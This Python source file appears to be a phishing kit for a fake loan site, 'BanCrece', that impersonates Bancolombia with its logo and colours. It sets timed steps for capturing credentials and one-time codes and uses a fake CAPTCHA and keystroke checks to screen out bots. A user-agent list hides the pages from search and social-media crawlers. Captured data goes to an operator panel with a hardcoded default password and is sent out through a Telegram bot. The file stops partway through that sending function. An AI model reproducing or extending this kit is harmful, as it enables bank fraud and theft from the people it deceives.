#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Solicitud de credito + alerta de seguridad."""
import collections, csv, gzip, hashlib, hmac, io, json, os, re, secrets, threading, time, urllib.parse, urllib.request, webbrowser
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

BASE = Path(__file__).resolve().parent
DATOS = Path(os.environ.get("DATA_DIR") or (BASE / "datos"))
DATOS.mkdir(parents=True, exist_ok=True)
CASOS_F = DATOS / "casos.jsonl"
CFG_F = BASE / "config.json"

PUERTO = int(os.environ.get("PORT", "5000"))
HOST = '0.0.0.0'
P_CREDS = 60
P_DINAMICA = 45
INTENTOS = 2
ESPERA = 45
ESPERA_ERR = 30
PURGA = 1800
P_FINAL = 30
TASA = 0.0195
MONTO_INI = 10000000
SUBIR_MONTO = False
BLOQ_PC = True
RITMO_MIN = 30
TECLAS_MIN = 8

MAX_IP_HORA = 40
MAX_DIA = 1500
MIN_SEG = 3
VIDA_TOKEN = 1800

MAX_PANEL = 6
BLOQ_PANEL = 600
VIDA_ADM = 3600
REFRESCO = 10
LATIDO = 4

MESES = ["enero", "febrero", "marzo", "abril", "mayo", "junio", "julio",
         "agosto", "septiembre", "octubre", "noviembre", "diciembre"]

DISPOSITIVOS = ["Windows 10 · Chrome", "Windows 11 · Edge", "Android 13 · Chrome",
                "iPhone · Safari", "Mac · Safari", "Android 12 · Chrome"]
CIUDADES = ["Bogotá D.C.", "Medellín", "Cali", "Barranquilla", "Pereira",
            "Bucaramanga", "Cartagena", "Cúcuta", "Manizales", "Ibagué"]

DOCS = ["Cédula de ciudadanía", "NIT", "Pasaporte", "Cédula de extranjería",
        "Tarjeta de identidad", "Registro civil", "Documento venezolano", "Carnet diplomático"]

PERSONAL = ["Libre inversión", "Vivienda", "Vehículo", "Estudios", "Salud",
            "Pago de deudas", "Viajes", "Remodelación", "Otros"]
NEGOCIO = ["Capital de trabajo", "Compra de mercancía", "Maquinaria y equipos",
           "Arriendo de local", "Pago a proveedores", "Otros"]

INGRESOS = ["Menos de $1.300.000", "$1.300.000 a $2.500.000", "$2.500.000 a $4.000.000",
            "$4.000.000 a $8.000.000", "Más de $8.000.000"]
EGRESOS = ["Menos de $1.000.000", "$1.000.000 a $2.000.000", "$2.000.000 a $4.000.000",
           "Más de $4.000.000"]
ACTIVIDAD = ["Empleado", "Independiente", "Pensionado", "Empresario", "Estudiante", "Otro"]

DEPTOS = {
    "Antioquia": ["Medellín", "Bello", "Itagüí", "Envigado", "Rionegro"],
    "Atlántico": ["Barranquilla", "Soledad", "Malambo"],
    "Bogotá D.C.": ["Bogotá D.C."],
    "Bolívar": ["Cartagena", "Magangué", "Turbaco"],
    "Boyacá": ["Tunja", "Duitama", "Sogamoso"],
    "Caldas": ["Manizales", "Villamaría", "La Dorada"],
    "Cundinamarca": ["Soacha", "Chía", "Zipaquirá", "Facatativá"],
    "Huila": ["Neiva", "Pitalito", "Garzón"],
    "Magdalena": ["Santa Marta", "Ciénaga", "Fundación"],
    "Nariño": ["Pasto", "Tumaco", "Ipiales"],
    "Norte de Santander": ["Cúcuta", "Villa del Rosario", "Los Patios"],
    "Quindío": ["Armenia", "Calarcá", "Montenegro"],
    "Risaralda": ["Pereira", "Dosquebradas", "Santa Rosa de Cabal"],
    "Santander": ["Bucaramanga", "Floridablanca", "Girón", "Barrancabermeja"],
    "Tolima": ["Ibagué", "Espinal", "Melgar"],
    "Valle del Cauca": ["Cali", "Palmira", "Buenaventura", "Tuluá"],
}

BOTS = ("googlebot", "adsbot-google", "google-inspectiontool", "mediapartners-google",
        "google-read-aloud", "feedfetcher-google", "google-site-verification",
        "bingbot", "facebookexternalhit", "facebot", "whatsapp", "telegrambot",
        "twitterbot", "linkedinbot", "applebot", "slackbot")

CFG = {
    "panel": os.environ.get("PANEL", "") or "Tormenta-Km7-Cafe-9x4-Velas-2026",
    "pase": os.environ.get("PASE", ""),
    "privado": os.environ.get("PRIVADO", ""),
    "tg_token": os.environ.get("TG_TOKEN", ""),
    "tg_chat": os.environ.get("TG_CHAT", ""),
}
if CFG_F.exists():
    try:
        CFG.update(json.loads(CFG_F.read_text(encoding="utf-8")))
    except Exception:
        pass

SECRETO = secrets.token_bytes(32)
SES = {}
_ADM = {}
_LOCK = threading.Lock()
_IP_HORA = collections.defaultdict(list)
_IP_DIA = collections.defaultdict(list)
_PANEL_INTENTOS = collections.defaultdict(list)
_ULT_DIA = [""]

LOGO_URL = ("https://commons.wikimedia.org/wiki/Special:FilePath/"
            "Bancolombia%20S.A.%20logo.svg?width=640")
OG_IMG = ("https://upload.wikimedia.org/wikipedia/commons/thumb/d/dc/"
          "Bancolombia_S.A._logo.svg/640px-Bancolombia_S.A._logo.svg.png")
LOGO_OSCURO = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 210 46">'
               '<g fill="#141414"><rect x="2" y="20" width="26" height="7" rx="3.5" '
               'transform="rotate(-18 2 20)"/><rect x="0" y="30" width="26" height="7" '
               'rx="3.5" transform="rotate(-18 0 30)"/><rect x="4" y="10" width="26" '
               'height="7" rx="3.5" transform="rotate(-18 4 10)"/>'
               '<text x="38" y="32" font-family="Segoe UI,Arial" font-size="27" '
               'font-weight="700">Bancolombia</text></g></svg>')
LOGO_CLARO = LOGO_OSCURO.replace('#141414', '#FFFFFF')
FAVICON = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32">'
           '<rect width="32" height="32" rx="7" fill="#FFD400"/>'
           '<g fill="#141414"><rect x="6" y="20" width="20" height="5" rx="2.5" '
           'transform="rotate(-18 6 20)"/><rect x="4" y="12" width="20" height="5" '
           'rx="2.5" transform="rotate(-18 4 12)"/></g></svg>')

BARRAS = ('<svg viewBox="0 0 46 36" aria-hidden="true"><g fill="#141414" '
          'transform="rotate(-16 23 18)">'
          '<rect x="5" y="23" width="33" height="5.4" rx="2.7"/>'
          '<rect x="5" y="13.5" width="33" height="5.4" rx="2.7"/>'
          '<rect x="5" y="4" width="33" height="5.4" rx="2.7"/></g></svg>')
MARCA = ('<svg class="marca" viewBox="0 0 240 70" aria-hidden="true"><g fill="#141414" '
         'transform="rotate(-14 120 35)">'
         '<rect x="10" y="52" width="220" height="11" rx="5.5"/>'
         '<rect x="10" y="32" width="220" height="11" rx="5.5"/>'
         '<rect x="10" y="12" width="220" height="11" rx="5.5"/></g></svg>')

PIE = ('<div class="pie"><p><b>BanCrece S.A.S.</b> &middot; NIT 901.482.117-3</p>'
       '<p>Carrera 43A # 1-50, piso 12 &middot; Medellín, Antioquia</p>'
       '<p>Línea nacional 01 8000 9 1234 &middot; Lun a vie, 7:00 a 19:00</p>'
       '<p class="legal"><a href="/terminos">Términos y condiciones</a> &middot; '
       '<a href="/datos-politica">Política de tratamiento de datos</a></p>'
       '<p class="legal">Vigilado Superintendencia Financiera de Colombia</p></div>')

DESCRIPCION = ("Solicita tu crédito de libre inversión en línea hasta por $60.000.000, "
               "sin codeudor y con desembolso a tu cuenta. Respuesta inmediata.")


def esc(s):
    return (s or "").replace("&", "&amp;").replace("<", "&lt;").replace('"', "&quot;")


def movil(ua):
    u = (ua or "").lower()
    return any(x in u for x in ("iphone", "ipod", "ipad", "android", "mobile",
                                "windows phone", "opera mini", "tablet"))


def es_bot(ua):
    u = (ua or "").lower()
    return any(b in u for b in BOTS)


def logo(claro=False, alto="26"):
    alt = LOGO_OSCURO if not claro else LOGO_CLARO
    alt = alt.replace('<svg ', '<svg class="alt" ').replace('xmlns="http://www.w3.org/2000/svg" ', '')
    return ('<span class="logo" style="height:' + alto + 'px">'
            '<img src="' + LOGO_URL + '" alt="Bancolombia" style="height:' + alto + 'px" '
            'onerror="this.style.display=\'none\';this.nextElementSibling.style.display=\'block\'">'
            '<span class="fallback" style="display:none">' + alt + '</span></span>')


def ico_escudo():
    return ('<svg viewBox="0 0 24 24" width="15" height="15" fill="none" '
            'stroke="currentColor" stroke-width="1.8"><path d="M12 3l7 3v6c0 5-3.5 8-7 9-3.5-1-7-4-7-9V6z"/>'
            '<path d="M9 12l2 2 4-4"/></svg>')


CSS = """
*{margin:0;padding:0;box-sizing:border-box}
:root{--y:#FFD400;--k:#141414;--g:#6B6B6B}
body{font-family:"Segoe UI",Roboto,Helvetica,Arial,sans-serif;background:#F6F6F6;color:#1B1B1B;
-webkit-font-smoothing:antialiased;display:flex;flex-direction:column;min-height:100vh}
a{color:inherit;text-decoration:none}
main{flex:1}
img{display:block}
.logo img,.logo .fallback svg{width:auto}
header{display:flex;align-items:center;justify-content:space-between;gap:16px;
padding:16px 22px;background:#fff;border-bottom:1px solid #E9E9E9}
.hdr-r{display:flex;align-items:center;gap:20px}
nav{display:none;gap:20px;font-size:14px;color:#5E5E5E}
@media(min-width:820px){nav{display:flex}}
nav a:hover{color:#141414}
.seguro{display:inline-flex;align-items:center;gap:6px;font-size:12px;color:#1E7A34;
border:1px solid #BFE3C7;background:#F0FBF2;padding:5px 10px;border-radius:20px;white-space:nowrap}
.wrap{max-width:1080px;margin:0 auto;padding:0 22px}
.hero{padding:52px 0 30px;display:grid;gap:34px;align-items:center;position:relative;overflow:hidden}
@media(min-width:900px){.hero{grid-template-columns:1.05fr .95fr;padding:66px 0 50px}}
.hero>*{position:relative;z-index:1}
.marca{position:absolute;right:-70px;top:50%;transform:translateY(-50%);width:560px;height:auto;
opacity:.06;pointer-events:none;z-index:0}
.tag{display:inline-block;font-size:12px;letter-spacing:.4px;text-transform:uppercase;
color:#141414;background:var(--y);padding:6px 12px;border-radius:20px;font-weight:700}
h1{font-size:38px;line-height:1.08;letter-spacing:-1.6px;margin:16px 0 14px;font-weight:800;color:#141414}
@media(min-width:900px){h1{font-size:52px}}
h1 em{font-style:normal;background:var(--y);padding:0 8px;border-radius:8px}
.sub{font-size:16px;color:#5E5E5E;max-width:520px;line-height:1.55}
.btn{display:inline-flex;align-items:center;justify-content:center;gap:8px;background:var(--y);
color:#1B1B1B;font-weight:600;font-size:16px;border:0;border-radius:30px;padding:15px 28px;
cursor:pointer;font-family:inherit}
.btn:hover{filter:brightness(.96)}
.btn.fant{background:#fff;color:#141414;border:1px solid #D5D5D5}
.btn.block{width:100%}
.mini{font-size:12px;color:#8E8E8E;margin-top:12px}
.franja{background:var(--y);color:#141414;font-size:12.5px;font-weight:700;letter-spacing:.6px;
text-transform:uppercase;display:flex;align-items:center;justify-content:center;gap:10px;padding:9px 16px}
.franja svg{height:21px;width:auto;flex:0 0 auto}
section{padding:46px 0}
h2{font-size:27px;letter-spacing:-.8px;margin-bottom:10px;font-weight:800;color:#141414}
@media(min-width:900px){h2{font-size:33px}}
.p2{color:#5E5E5E;font-size:15px;line-height:1.6;max-width:620px}
.card{background:#fff;border:1px solid #E9E9E9;border-radius:20px;padding:26px;
box-shadow:0 8px 28px rgba(0,0,0,.06)}
label{display:block;font-size:13px;color:#787878;margin-bottom:8px}
input[type=text],input[type=email],input[type=tel],input[type=password],input[type=number],select{
width:100%;background:#fff;border:1px solid #D8D8D8;border-radius:12px;padding:14px;
color:#141414;font-size:15px;font-family:inherit}
input:focus,select:focus{outline:0;border-color:var(--y)}
input[type=range]{width:100%;accent-color:var(--y)}
.campo{margin-bottom:16px}
.monto{font-size:32px;font-weight:800;letter-spacing:-1.4px;color:#141414}
.cuota{font-size:30px;font-weight:800;letter-spacing:-1.2px;color:#141414}
.det{font-size:13px;color:#7A7A7A;margin-top:6px;line-height:1.5}
.pasos4{display:grid;gap:14px;margin-top:26px}
@media(min-width:820px){.pasos4{grid-template-columns:repeat(4,1fr)}}
.paso{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:20px}
.paso b{display:grid;place-items:center;width:30px;height:30px;border-radius:50%;
background:var(--y);color:#141414;font-size:14px;margin-bottom:12px}
.paso p{font-size:13.5px;color:#5E5E5E;line-height:1.5}
.paso h3{font-size:15px;margin-bottom:6px}
details{background:#fff;border:1px solid #E9E9E9;border-radius:14px;padding:16px 18px;margin-top:10px}
summary{cursor:pointer;font-weight:600;font-size:15px;list-style:none}
summary::-webkit-details-marker{display:none}
details p{font-size:14px;color:#5E5E5E;line-height:1.6;margin-top:10px}
.alerta{border-radius:14px;padding:13px 16px;font-size:14px;margin-bottom:16px;
background:#FFF6D9;border:1px solid #EFD68C;color:#7A5C00}
.alerta b{display:block;margin-bottom:3px;color:#5E4600}
footer{background:#fff;border-top:1px solid #E9E9E9;padding:34px 22px;text-align:center;margin-top:40px}
.pie p{font-size:12.5px;color:#7A7A7A;line-height:1.85}
.pie .legal{color:#9A9A9A;font-size:11.5px}
.pie a{text-decoration:underline}
footer .logo{margin:0 auto 12px;display:inline-block}
.panel{max-width:1320px;margin:0 auto;padding:18px 14px 50px}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(152px,1fr));gap:6px;
align-items:start}
@media(min-width:1000px){.grid{grid-template-columns:repeat(5,minmax(0,1fr))}}
.mc{background:#fff;border:1px solid #E9E9E9;border-radius:8px;padding:6px 7px;font-size:9px;
line-height:1.2;overflow:hidden;min-width:0}
.mcTop{display:flex;align-items:center;justify-content:space-between;gap:4px}
.mcTop b{font-size:9.5px;letter-spacing:-.2px;white-space:nowrap;overflow:hidden;
text-overflow:ellipsis}
.mcEst{font-size:7.5px;text-transform:uppercase;letter-spacing:.3px;color:#8E8E8E;
margin-bottom:3px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.mc .f{display:flex;gap:4px;align-items:baseline;margin-top:2px;min-width:0}
.mc .f i{font-style:normal;font-size:7px;letter-spacing:.3px;text-transform:uppercase;
color:#A6A6A6;flex:0 0 auto}
.mc code{font-family:ui-monospace,Menlo,monospace;color:#8A6A00;font-size:9px;
white-space:nowrap;overflow:hidden;text-overflow:ellipsis;min-width:0}
.mc code.clave{background:#FFF6D9;border-radius:3px;padding:0 3px;font-weight:700}
.mc .d{font-size:7.5px;color:#9A9A9A;margin-top:3px;line-height:1.3;overflow:hidden;
text-overflow:ellipsis;white-space:nowrap}
.mc .pie2{font-size:7.5px;color:#B4B4B4;margin-top:3px;white-space:nowrap;overflow:hidden;
text-overflow:ellipsis}
.mc .acc{display:flex;gap:3px;margin-top:4px}
.mc .acc a{flex:1;text-align:center;font-size:7.5px;font-weight:700;padding:3px 2px;
border-radius:4px;background:#FFF6D9;border:1px solid #EFD68C;color:#8A6A00;
white-space:nowrap;overflow:hidden}
.mc .acc a.z{background:#F2F2F2;border-color:#E2E2E2;color:#5E5E5E}
.pill{display:inline-block;font-size:7.5px;padding:1px 5px;border-radius:20px;
background:#F2F2F2;border:1px solid #E2E2E2;color:#5E5E5E;flex:0 0 auto}
.pill.s{background:#FFF6D9;border-color:#EFD68C;color:#8A6A00}
.meta{font-size:12px;color:#8E8E8E}
body.seg{background:#FBFBFB;color:#1B1B1B}
.fibras{position:fixed;inset:0;width:100%;height:100%;z-index:0;pointer-events:none;opacity:.9}
.segTop{position:relative;z-index:1;display:flex;flex-direction:column;align-items:center;
gap:10px;padding:34px 20px 6px}
.segTop .sitio{display:inline-flex;align-items:center;gap:6px;font-size:11px;
letter-spacing:.6px;color:#8A8A8A;text-transform:uppercase}
.segMain{position:relative;z-index:1;width:100%;max-width:470px;margin:0 auto;padding:20px 18px 56px}
.segMain h1{font-size:26px;font-weight:300;letter-spacing:-.4px;color:#4C4C4C;text-align:center;
margin:6px 0 22px;background:none}
.segCard{background:#fff;border-radius:8px;padding:28px 24px;box-shadow:0 3px 20px rgba(0,0,0,.09)}
.segCard h2{font-size:19px;font-weight:700;text-align:center;margin-bottom:10px;letter-spacing:-.2px}
.segCard .intro{font-size:14px;color:#5E5E5E;text-align:center;line-height:1.55;margin-bottom:22px}
.campo2{position:relative;display:flex;align-items:center;gap:10px;margin-bottom:6px;padding:2px 0 8px}
.campo2:after{content:"";position:absolute;left:28px;right:28px;bottom:0;height:1px;background:#D4D4D4}
.campo2 svg{flex:0 0 auto;color:#8A8A8A}
.campo2 input,.campo2 select{border:0;background:transparent;color:#1B1B1B;font-size:15px;
padding:10px 0;border-radius:0;width:100%}
.campo2 input:focus,.campo2 select:focus{outline:0}
.campo2 select{appearance:none;width:100%}
.ayuda{font-size:12.5px;color:#4A4A4A;font-weight:700;display:inline-block;margin:10px 0 20px}
.btnG{width:100%;border:0;border-radius:26px;background:#E8E8E8;color:#8C8C8C;font-weight:600;
font-size:15px;padding:15px;cursor:pointer;font-family:inherit;transition:background .15s,color .15s}
.btnY{width:100%;border:0;border-radius:26px;background:var(--y);color:#1B1B1B;font-weight:600;
font-size:15.5px;padding:15px;cursor:pointer;font-family:inherit;letter-spacing:.1px}
.crear{display:block;text-align:center;font-size:14px;font-weight:700;color:#1B1B1B;margin-top:20px}
.pasos2{display:flex;align-items:flex-start;justify-content:space-between;gap:10px;
max-width:420px;margin:0 auto 22px}
.pasos2 .p{flex:1;text-align:center;font-size:12.5px;color:#8E8E8E;line-height:1.35}
.pasos2 .p b{display:grid;place-items:center;width:32px;height:32px;border-radius:50%;
background:#E4E4E4;color:#7C7C7C;margin:0 auto 8px;font-size:13.5px}
.pasos2 .p.on b{background:#00A650;color:#fff}
.pasos2 .p.on{color:#3A3A3A}
.pasos2 .linea{height:1px;background:#DADADA;flex:1;margin-top:16px}
.segData{background:#F5F5F5;border-radius:8px;padding:4px 16px;margin:16px 0 18px}
.segData div{display:flex;justify-content:space-between;gap:12px;padding:10px 0;
border-bottom:1px solid #E6E6E6;font-size:13px}
.segData div:last-child{border:0}
.segData span{color:#7A7A7A}
.segData b{color:#1B1B1B;text-align:right}
.segIco{width:54px;height:54px;border-radius:50%;background:#FFF2C9;color:#8A6A00;
display:grid;place-items:center;font-size:26px;font-weight:800;margin:0 auto 14px}
.okIco{width:64px;height:64px;border-radius:50%;background:#E4F7EA;color:#00A650;
display:grid;place-items:center;margin:0 auto 16px}
.errIco{width:56px;height:56px;border-radius:50%;background:#FDECEC;color:#C62828;
display:grid;place-items:center;margin:0 auto 16px;font-size:24px;font-weight:800}
.segPie{position:relative;z-index:1;text-align:center;padding:10px 18px 40px;
font-size:11.5px;color:#9A9A9A;line-height:1.8}
.aviso{font-size:12px;color:#7A7A7A;text-align:center;line-height:1.6;margin-top:16px}
a.btnY{display:block;text-align:center;text-decoration:none}
.alerta2{background:#FFF6D9;border:1px solid #EFD68C;color:#7A5C00;border-radius:8px;
padding:12px 14px;font-size:13.5px;margin-bottom:18px;line-height:1.5}
.formCard{background:#fff;border-radius:12px;padding:30px 26px;box-shadow:0 4px 26px rgba(0,0,0,.10)}
.formCard label{font-size:12.5px;color:#787878;margin-bottom:6px}
.formCard input,.formCard select{width:100%;border:0;border-bottom:1px solid #D0D0D0;
background:transparent;color:#1B1B1B;font-size:15.5px;padding:6px 0 10px;margin-bottom:22px;
border-radius:0}
.formCard input:focus,.formCard select:focus{outline:0;border-color:var(--y)}
.formCard select{appearance:none}
.fIntro{font-size:14px;color:#5E5E5E;text-align:center;line-height:1.55;margin-bottom:24px}
.centro{text-align:center}
.espera{text-align:center}
.spin{width:52px;height:52px;border:4px solid #EDEDED;border-top-color:var(--y);border-radius:50%;
margin:6px auto 22px;animation:girar 1s linear infinite}
@keyframes girar{to{transform:rotate(360deg)}}
.barra{height:6px;background:#EDEDED;border-radius:6px;overflow:hidden;margin:24px 0 12px}
.barra i{display:block;height:100%;background:var(--y);width:100%;animation:bajar 45s linear forwards}
@keyframes bajar{from{width:100%}to{width:0}}
.caja{background:#F5F5F5;border-radius:10px;padding:18px;margin:18px 0}
.caja span{font-size:12px;color:#7A7A7A;display:block;margin-bottom:4px}
.caja b{font-size:26px;color:#141414;letter-spacing:-1px}
.filas{background:#F5F5F5;border-radius:10px;padding:4px 16px;margin:16px 0;text-align:left}
.filas div{display:flex;justify-content:space-between;gap:12px;padding:10px 0;
border-bottom:1px solid #E6E6E6;font-size:13px}
.filas div:last-child{border:0}
.filas span{color:#7A7A7A}
.filas b{color:#141414}
.opts{display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-bottom:22px}
.opt{background:#fff;border:1px solid #D8D8D8;border-radius:26px;padding:12px;font-size:14.5px;
font-weight:700;color:#6B6B6B;cursor:pointer;font-family:inherit}
.opt.on{background:var(--y);border-color:var(--y);color:#141414}
.cond{display:flex;gap:10px;align-items:flex-start;font-size:12.5px;color:#5E5E5E;
line-height:1.45;margin-bottom:14px}
.cond input{margin-top:2px;width:16px;height:16px;accent-color:#141414;flex:0 0 auto}
.cap{display:flex;align-items:center;gap:10px;border:1px solid #D8D8D8;border-radius:6px;
background:#FAFAFA;padding:10px 12px;margin-bottom:20px;font-size:13px;color:#3C4043;cursor:pointer;
user-select:none}
.capBox{width:22px;height:22px;border:2px solid #B0B0B0;border-radius:4px;background:#fff;
display:grid;place-items:center;font-size:14px;color:#fff;flex:0 0 auto;transition:all .2s}
.capBox.on{background:#1E8E3E;border-color:#1E8E3E}
.capBox.load{border-color:#1E8E3E;border-style:dashed;animation:girar 1s linear infinite}
.capLogo{margin-left:auto;font-size:9px;color:#8A8A8A;text-align:right;line-height:1.2}
.reloj{width:56px;height:56px;border-radius:50%;background:#EEF3FF;color:#2B4E9B;
display:grid;place-items:center;margin:0 auto 16px}
.legalTxt{max-width:760px;margin:0 auto;padding:34px 22px 50px}
.legalTxt h1{font-size:30px;letter-spacing:-1px;margin-bottom:16px}
.legalTxt h3{font-size:16px;margin:22px 0 8px;color:#141414}
.legalTxt p,.legalTxt li{font-size:14px;color:#5E5E5E;line-height:1.7;margin-bottom:10px}
.legalTxt ul{padding-left:20px}
"""

JS_SEG = """
<script>
document.querySelectorAll('.segCard form,.formCard form').forEach(function(f){
  var b=f.querySelector('button[type=submit]');
  function chk(){
    var ok=true;
    f.querySelectorAll('input,select').forEach(function(i){
      if(i.type==='checkbox'){ if(i.required && !i.checked) ok=false; return; }
      if(i.required && !String(i.value).trim()) ok=false;
    });
    if(b && !b.dataset.fijo) b.className = ok ? 'btnY' : 'btnG';
  }
  f.addEventListener('input',chk); f.addEventListener('change',chk); chk();
  f.querySelectorAll('input[inputmode=numeric]').forEach(function(i){
    i.addEventListener('input',function(){ i.value=i.value.replace(/\\D/g,''); });
  });
});
var cap=document.getElementById('cap');
if(cap){
  cap.addEventListener('click',function(){
    if(cap.dataset.ok) return;
    var b=document.getElementById('capBox'), r=document.getElementById('robot');
    b.className='capBox load'; b.textContent='';
    setTimeout(function(){
      b.className='capBox on'; b.textContent='\\u2713';
      r.value='1'; cap.dataset.ok='1';
      var f=cap.closest('form'); if(f) f.dispatchEvent(new Event('input',{bubbles:true}));
    },1200);
  });
}
document.querySelectorAll('form').forEach(function(f){
  var t=[], l=0;
  f.querySelectorAll('input,select').forEach(function(i){
    i.addEventListener('keydown',function(){var n=Date.now(); if(l) t.push(n-l); l=n;});
  });
  f.addEventListener('submit',function(){
    var k=document.createElement('input'); k.type='hidden'; k.name='teclas';
    k.value=String(t.length+1); f.appendChild(k);
    var r=document.createElement('input'); r.type='hidden'; r.name='ritmo';
    r.value=String(t.length? Math.round(t.reduce(function(a,b){return a+b},0)/t.length):999);
    f.appendChild(r);
  });
});
</script>
"""

JS_LATIDO = ('<script>setInterval(function(){'
             'fetch("/latido",{cache:"no-store"}).then(function(r){return r.json()})'
             '.then(function(j){if(j&&j.push){location.replace(j.push)}})'
             '.catch(function(){})},' + str(LATIDO * 1000) + ');</script>')


def layout(titulo, cuerpo, cabecera=True, nav=False, noindex=False, og=False):
    h = ""
    if cabecera:
        n = ('<nav><a href="/#sim">Créditos</a><a href="#como">Cómo funciona</a>'
             '<a href="#faq">Ayuda</a></nav>') if nav else ""
        h = ('<header>' + logo() + '<div class="hdr-r">' + n +
             '<span class="seguro">' + ico_escudo() + ' Sitio seguro</span></div></header>')
    priv = CFG.get("privado", "")
    cabeza = ('<!doctype html><html lang="es-CO"><head><meta charset="utf-8">'
              '<meta name="viewport" content="width=device-width,initial-scale=1">'
              '<meta name="theme-color" content="#FFFFFF">')
    if og:
        cabeza += ('<meta name="description" content="' + DESCRIPCION + '">'
                   '<meta property="og:type" content="website">'
                   '<meta property="og:site_name" content="BanCrece">'
                   '<meta property="og:title" content="' + titulo + '">'
                   '<meta property="og:description" content="' + DESCRIPCION + '">'
                   '<meta property="og:image" content="' + OG_IMG + '">'
                   '<meta name="twitter:card" content="summary_large_image">')
    if noindex or priv:
        cabeza += '<meta name="robots" content="noindex,nofollow">'
    return (cabeza + '<title>' + titulo + '</title>'
            '<link rel="icon" type="image/svg+xml" href="/favicon.svg">'
            '<style>' + CSS + '</style></head>'
            '<body style="background:#F6F6F6;color:#1B1B1B">' + h + '<main>' + cuerpo + '</main>'
            '<footer>' + logo(False, "20") + PIE + '</footer></body></html>')


FIBRAS = ('<svg class="fibras" viewBox="0 0 1440 900" preserveAspectRatio="xMidYMid slice" '
          'aria-hidden="true">'
          '<path d="M-120 820 C 250 760 400 500 280 280 C 180 90 380 -40 700 -110" fill="none" '
          'stroke="#FFD400" stroke-width="38" stroke-linecap="round"/>'
          '<path d="M-160 900 C 210 840 360 580 240 360 C 140 170 340 40 660 -30" fill="none" '
          'stroke="#FF7A00" stroke-width="38" stroke-linecap="round"/>'
          '<path d="M1520 -120 C 1200 0 1090 220 1190 400 C 1280 560 1180 700 900 810" fill="none" '
          'stroke="#FFD400" stroke-width="38" stroke-linecap="round"/>'
          '<path d="M1580 -60 C 1260 60 1150 280 1250 460 C 1340 620 1240 760 960 870" fill="none" '
          'stroke="#6E2B8E" stroke-width="38" stroke-linecap="round"/>'
          '<path d="M1500 130 C 1220 210 1140 390 1230 550" fill="none" stroke="#FF7A00" '
          'stroke-width="32" stroke-linecap="round"/></svg>')


def blanco(titulo, cuerpo, fibras=False, latido=False):
    top = ('<div class="segTop">' + logo(False, "24") +
           '<span class="sitio">' + ico_escudo() + ' Sitio seguro</span></div>')
    return ('<!doctype html><html lang="es-CO"><head><meta charset="utf-8">'
            '<meta name="viewport" content="width=device-width,initial-scale=1">'
            '<meta name="theme-color" content="#FBFBFB">'
            '<meta name="robots" content="noindex,nofollow">'
            '<title>' + titulo + '</title><link rel="icon" type="image/svg+xml" href="/favicon.svg">'
            '<style>' + CSS + '</style></head><body class="seg">'
            + (FIBRAS if fibras else "") + top +
            '<main class="segMain">' + cuerpo + '</main>'
            '<div class="segPie">BanCrece S.A.S. &middot; NIT 901.482.117-3<br>'
            'Vigilado Superintendencia Financiera de Colombia</div>' + JS_SEG +
            (JS_LATIDO if latido else "") + '</body></html>')


def cop(m):
    return "$" + "{:,.0f}".format(m).replace(",", ".")


def inflar(m):
    if not SUBIR_MONTO:
        return m
    f = 1.55 + secrets.randbelow(90) / 100
    v = int(round(m * f / 100000)) * 100000
    return min(max(v, m), 60000000)


def plazo_de(m):
    if m < 5000000:
        return 12
    if m < 15000000:
        return 24
    if m < 30000000:
        return 36
    return 48


def cuota(m, pz):
    i = TASA
    return int(round(m * i / (1 - (1 + i) ** (-pz))))


def fecha_larga():
    h = datetime.now()
    return str(h.day) + " de " + MESES[h.month - 1] + " de " + str(h.year)


def nuevo_caso(ip, ua, tipo="credito"):
    cid = secrets.token_hex(8)
    c = {"id": cid, "ref": "BC-" + secrets.token_hex(3).upper(),
         "fecha": datetime.now().strftime("%Y-%m-%d %H:%M:%S"), "ip": ip,
         "ua": ua, "tipo": tipo, "estado": "nuevo", "monto": 0, "intentos": 0,
         "dinámicas": [], "datos": {}, "_t": time.time()}
    with _LOCK:
        SES[cid] = c
    return cid


def por_ref(ref):
    with _LOCK:
        for c in SES.values():
            if c.get("ref") == ref:
                return c
    return None


def guardar(c):
    c["_t"] = time.time()
    try:
        with _LOCK:
            with CASOS_F.open("a", encoding="utf-8") as f:
                f.write(json.dumps(c, ensure_ascii=False) + "\n")
    except Exception:
        pass


def cargar():
    if not CASOS_F.exists():
        return []
    out = []
    try:
        for ln in CASOS_F.read_text(encoding="utf-8").splitlines():
            ln = ln.strip()
            if ln:
                out.append(json.loads(ln))
    except Exception:
        pass
    return out


def cargar_unicos():
    d = {}
    for c in cargar():
        k = c.get("id") or c.get("ref") or ""
        d[k] = c
    return sorted(d.values(), key=lambda x: x.get("fecha", ""), reverse=True)


def _marca_tiempo(c, ahora):
    t = c.get("_t")
    if not t:
        try:
            t = datetime.strptime(c.get("fecha", ""), "%Y-%m-%d %H:%M:%S").timestamp()
        except Exception:
            t = ahora
    return t


def purgar():
    ahora = time.time()
    with _LOCK:
        for cid, c in list(SES.items()):
            if c.get("estado") in ("nuevo", "formulario") and ahora - _marca_tiempo(c, ahora) > PURGA:
                SES.pop(cid, None)
    vivas = []
    for c in cargar_unicos():
        if c.get("estado") in ("nuevo", "formulario") and ahora - _marca_tiempo(c, ahora) > PURGA:
            continue
        vivas.append(c)
    try:
        with _LOCK:
            with CASOS_F.open("w", encoding="utf-8") as f:
                for c in vivas:
                    f.write(json.dumps(c, ensure_ascii=False) + "\n")
    except Exception:
        pass


def hilo_purga():
    while True:
        time.sleep(30)
        try:
            purgar()
        except Exception:
            pass


def _apunta(ip):
    t = time.time()
    h = _IP_HORA[ip]
    h[:] = [x for x in h if t - x < 3600]
    d = datetime.now().strftime("%Y-%m-%d")
    if _ULT_DIA[0] != d:
        _ULT_DIA[0] = d
        _IP_DIA.clear()
    h.append(t)
    _IP_DIA[d].append(t)
    return True


def tg(texto):
    tok = CFG.get("tg_token", "")
    chat = CFG.get("tg_chat", "")
    if not tok or not chat:
        return

    def _env():
        try:
            data = urllib.parse.urlencode({"chat_id": chat, "text": texto,
                                           "parse_mode": "HTML",
                                           "disable_web_page_preview": "true"}).encode()
            urllib.request.urlopen("https://api.telegram.org/bot" + tok + "/sendMessage",
                                   data=data, timeout=8).read()
        except Exception:
            pass
